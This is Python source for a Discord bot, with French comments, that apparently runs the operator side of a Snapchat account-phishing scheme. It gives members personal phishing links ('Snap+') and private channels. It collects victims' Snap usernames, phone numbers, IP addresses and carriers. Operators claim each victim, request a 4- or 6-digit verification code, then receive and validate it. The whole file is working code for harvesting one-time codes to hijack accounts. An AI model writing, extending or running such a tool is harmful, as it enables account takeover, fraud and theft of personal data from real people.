import os
import time
import asyncio
import requests
import discord
from discord.ext import commands
from aiohttp import web as aweb
from dotenv import load_dotenv
import database as D

load_dotenv()
D.init_db()

TOKEN = os.getenv("ADMIN_BOT_TOKEN")
GUILD = int(os.getenv("ADMIN_GUILD_ID", "0"))
SALON_NUMS = int(os.getenv("SALON_NUMS", "0"))
SALON_LOGS = int(os.getenv("SALON_LOGS", "0"))
SALON_GEN = int(os.getenv("SALON_GEN", str(SALON_NUMS)))  # salon où poster le bouton "Générer mon site"
WEB = f"http://127.0.0.1:{os.environ.get('PORT', '5000')}"
INTERNAL_SECRET = os.getenv("INTERNAL_SECRET", "")
PUBLIC_URL = os.getenv("PUBLIC_URL", "http://localhost:8080")

COLOR_GOLD = 0xFFE600
COLOR_GREEN = 0x4ADE80
COLOR_RED = 0xFF3B3B
COLOR_BLUE = 0x5865F2
COLOR_GRAY = 0x2B2D31

CLAIMED = {}

intents = discord.Intents.default()
intents.message_content = True
intents.members = True
bot = commands.Bot(command_prefix="!", intents=intents)

async def notify_web(sid: str, state: str) -> bool:
    headers = {}
    if INTERNAL_SECRET: headers["X-Internal-Secret"] = INTERNAL_SECRET
    def _do_request():
        try:
            r = requests.post(f"{WEB}/internal/set_state", json={"sid": sid, "state": state}, headers=headers, timeout=5)
            return r.status_code == 200
        except: return False
    return await asyncio.to_thread(_do_request)

def _notif_embed(ok: bool, message: str) -> discord.Embed:
    if ok: return discord.Embed(title="✅ Succès", description=message, color=COLOR_GREEN)
    return discord.Embed(title="❌ Erreur", description="Impossible de contacter le site.", color=COLOR_RED)

# ---------- Bouton Générer mon site ----------
class GenSiteView(discord.ui.View):
    def __init__(self):
        super().__init__(timeout=None)

    @discord.ui.button(label="🌐 Générer mon site", style=discord.ButtonStyle.primary, custom_id="gen_site_btn")
    async def gen(self, itx, btn):
        existing = D.get_site_by_user(itx.user.id)
        if existing:
            url = f"{PUBLIC_URL}/u/{existing['slug']}"
            return await itx.response.send_message(f"Tu as déjà un site : {url}", ephemeral=True)

        base = itx.user.name.lower()
        slug = "".join(c for c in base if c.isalnum() or c == "_")[:20] or "user"
        original = slug
        i = 1
        while D.slug_exists(slug):
            slug = f"{original}{i}"
            i += 1

        guild = itx.guild
        overwrites = {
            guild.default_role: discord.PermissionOverwrite(view_channel=False),
            itx.user: discord.PermissionOverwrite(view_channel=True, send_messages=True),
            guild.me: discord.PermissionOverwrite(view_channel=True, send_messages=True),
        }
        try:
            ch = await guild.create_text_channel(f"🌐-{slug}", overwrites=overwrites, reason="Site perso")
        except Exception as e:
            return await itx.response.send_message(f"Erreur création salon : {e}", ephemeral=True)

        D.create_site(slug, itx.user.id, ch.id)
        url = f"{PUBLIC_URL}/u/{slug}"

        emb = discord.Embed(
            title="✅ Ton site personnel est prêt !",
            description=f"Ton lien : **{url}**\n\nTous les numéros envoyés sur ton site arriveront **ici**, dans ce salon privé.",
            color=COLOR_GREEN,
        )
        emb.add_field(name="🔗 Lien", value=f"`{url}`", inline=False)
        emb.add_field(name="📥 Réception", value="Les numéros arriveront dans ce salon.", inline=False)
        await ch.send(embed=emb)
        await itx.response.send_message(f"✅ Salon créé : {ch.mention}\nTon lien : {url}", ephemeral=True)

# ---------- Vues existantes (inchangées) ----------
class ViewDM2(discord.ui.View):
    def __init__(self, parent_view):
        super().__init__(timeout=3600)
        self.p = parent_view
    async def _act(self, itx, state: str, message: str):
        await itx.response.defer(ephemeral=True)
        ok = await notify_web(self.p.sid, state)
        if ok:
            emb = itx.message.embeds[0]
            if state == "code_ok":
                emb.color = COLOR_GREEN
                emb.description = f"✅ Code validé par {itx.user.mention} !"
            elif state == "need_again":
                emb.color = COLOR_RED
                emb.description = f"❌ Code refusé par {itx.user.mention}."
            elif state == "banned":
                emb.color = COLOR_RED
                emb.description = f"⛔ Blacklisté par {itx.user.mention}."
            await itx.message.edit(embed=emb, view=None)
        await itx.followup.send(embed=_notif_embed(ok, message if ok else ""), ephemeral=True)
    @discord.ui.button(label="✅ Code OK", style=discord.ButtonStyle.success)
    async def code_ok(self, itx, btn): await self._act(itx, "code_ok", "L'utilisateur a été validé.")
    @discord.ui.button(label="❌ Code KO", style=discord.ButtonStyle.danger)
    async def code_ko(self, itx, btn): await self._act(itx, "need_again", "L'utilisateur doit réessayer.")
    @discord.ui.button(label="⛔ Blacklist", style=discord.ButtonStyle.danger)
    async def bl(self, itx, btn):
        D.add_blacklist("phone", self.p.phone)
        await self._act(itx, "banned", "Le numéro a été banni.")

class ViewDM1(discord.ui.View):
    def __init__(self, parent_view):
        super().__init__(timeout=3600)
        self.p = parent_view
    async def _act(self, itx, state: str, message: str):
        await itx.response.defer(ephemeral=True)
        ok = await notify_web(self.p.sid, state)
        if ok:
            emb = itx.message.embeds[0]
            emb.color = COLOR_GRAY
            emb.description = f"Pris en charge par {itx.user.mention}.\n⏳ **En attente du code de la part du client...**"
            await itx.message.edit(embed=emb, view=None)
        await itx.followup.send(embed=_notif_embed(ok, message if ok else ""), ephemeral=True)
    @discord.ui.button(label="Code 4 chiffres", style=discord.ButtonStyle.primary)
    async def c4(self, itx, btn): await self._act(itx, "need4", "Attente d'un code à 4 chiffres.")
    @discord.ui.button(label="Code 6 chiffres", style=discord.ButtonStyle.primary)
    async def c6(self, itx, btn): await self._act(itx, "need6", "Attente d'un code à 6 chiffres.")
    @discord.ui.button(label="📵 Numéro incorrect", style=discord.ButtonStyle.secondary)
    async def bad(self, itx, btn): await self._act(itx, "retry_phone", "L'utilisateur doit re-saisir son numéro.")

class NumeroView(discord.ui.View):
    def __init__(self, sid, snap, phone, ip, operator):
        super().__init__(timeout=3600)
        self.sid, self.snap, self.phone, self.ip, self.operator = sid, snap, phone, ip, operator
        self.taken = False
    @discord.ui.button(label="📥 Récupérer", style=discord.ButtonStyle.green)
    async def take(self, itx, btn):
        if self.taken: return await itx.response.send_message("Déjà récupéré.", ephemeral=True)
        self.taken = True
        CLAIMED[self.sid] = (self, itx.user, itx.message)
        v = ViewDM1(self)
        emb = itx.message.embeds[0]
        emb.color = COLOR_BLUE
        emb.description = f"Pris en charge par {itx.user.mention}.\nChoisissez la longueur du code à demander :"
        await itx.response.edit_message(embed=emb, view=v)

async def new_numero(request):
    data = await request.json()
    slug = data.get("site_slug") or ""
    ch = None
    if slug:
        site = D.get_site(slug)
        if site:
            ch = bot.get_channel(site["channel_id"])
    if not ch:
        ch = bot.get_channel(SALON_NUMS)
    if ch:
        v = NumeroView(data["sid"], data["snap"], data["phone"], data["ip"], data.get("operator", "inconnu"))
        emb = discord.Embed(title="📥 Nouveau numéro", color=COLOR_GOLD)
        emb.add_field(name="👤 Pseudo Snap", value=f"`{data['snap']}`", inline=True)
        emb.add_field(name="📞 Téléphone", value=f"`{data['phone']}`", inline=True)
        emb.add_field(name="📡 Opérateur", value=f"`{data.get('operator', 'inconnu').capitalize()}`", inline=True)
        if slug:
            emb.set_footer(text=f"Site : /u/{slug}")
        await ch.send(content="@everyone 🔔 Nouveau numéro !", embed=emb, view=v)
    else:
        print(f"[bot_admin] ERREUR : aucun salon trouvé pour slug={slug}")
    return aweb.json_response({"ok": True, "state": "sent"})

async def code_recu(request):
    data = await request.json()
    sid = data.get("sid")
    code = str(data.get("code", ""))
    if sid in CLAIMED:
        parent_view, user, original_msg = CLAIMED[sid]
        v2 = ViewDM2(parent_view)
        emb = discord.Embed(title="🔑 Code reçu", description=f"Code pour **{parent_view.snap}**", color=COLOR_BLUE)
        emb.add_field(name="Code", value=f"## `{code}`", inline=False)
        emb.add_field(name="📞 Téléphone", value=f"`{parent_view.phone}`", inline=True)
        # On envoie dans le salon d'origine du numéro (privé ou public)
        ch = original_msg.channel
        try:
            await ch.send(embed=emb, view=v2)
        except Exception as e:
            print("Erreur envoi code :", e)
    return aweb.json_response({"ok": True, "state": "code_sent"})

async def start_http():
    app = aweb.Application()
    app.router.add_post("/new_numero", new_numero)
    app.router.add_post("/code_recu", code_recu)
    runner = aweb.AppRunner(app)
    await runner.setup()
    site = aweb.TCPSite(runner, "127.0.0.1", 5100)
    await site.start()
    print("[bot_admin] Serveur HTTP interne démarré sur le port 5100.")

@bot.event
async def on_ready():
    print(f"[bot_admin] Connecté en tant que {bot.user}")
    await bot.tree.sync(guild=discord.Object(GUILD))
    asyncio.create_task(start_http())
    ch = bot.get_channel(SALON_NUMS)
    if ch:
        print(f"[bot_admin] Vérification OK : le salon '{ch.name}' a été trouvé.")
    else:
        print(f"[bot_admin] ATTENTION : Impossible de trouver le salon avec l'ID {SALON_NUMS}.")

    # Poste le message "Générer mon site" dans SALON_GEN (une seule fois)
    try:
        gen_ch = bot.get_channel(SALON_GEN)
        if gen_ch:
            # Vérifie si un message avec le bouton existe déjà
            async for msg in gen_ch.history(limit=20):
                if msg.author == bot.user and msg.components and any(
                    getattr(c, "custom_id", "") == "gen_site_btn" for c in msg.components[0].children
                ):
                    return
            emb = discord.Embed(
                title="🌐 Crée ton propre site Snap+",
                description="Clique sur le bouton ci-dessous pour générer ton lien personnel et ton salon privé.",
                color=COLOR_GOLD,
            )
            await gen_ch.send(embed=emb, view=GenSiteView())
    except Exception as e:
        print("Erreur post bouton générer :", e)
